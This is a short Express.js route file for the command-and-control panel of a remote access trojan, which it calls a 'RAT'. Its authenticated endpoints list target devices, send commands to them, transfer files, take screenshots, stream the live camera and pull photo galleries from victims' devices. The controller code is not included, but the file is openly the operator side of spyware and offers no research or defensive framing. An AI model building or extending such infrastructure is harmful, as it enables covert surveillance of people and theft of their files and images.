const express = require('express');
const router = express.Router();
const requireRatAuth = require('../middlewares/ratAuthMiddleware');
const ratController = require('../controllers/rat.controller');

// Semua endpoint RAT dilindungi requireRatAuth
router.get('/api/list-targets', requireRatAuth, ratController.listTargets);
router.post('/api/command/:deviceId', requireRatAuth, ratController.sendCommand);
router.get('/api/get-response/:deviceId', requireRatAuth, ratController.getResponse);
router.post('/api/download-file', requireRatAuth, ratController.downloadFile);
router.post('/api/upload-file', requireRatAuth, ratController.uploadFile);
router.post('/api/request-screenshot/:deviceId', requireRatAuth, ratController.requestScreenshot);
router.get('/api/screenshot/:deviceId', requireRatAuth, ratController.getScreenshot);
router.get('/api/live-camera/:deviceId', requireRatAuth, ratController.liveCamera);
router.get('/api/gallery/:deviceId', requireRatAuth, ratController.getGallery);

module.exports = router;
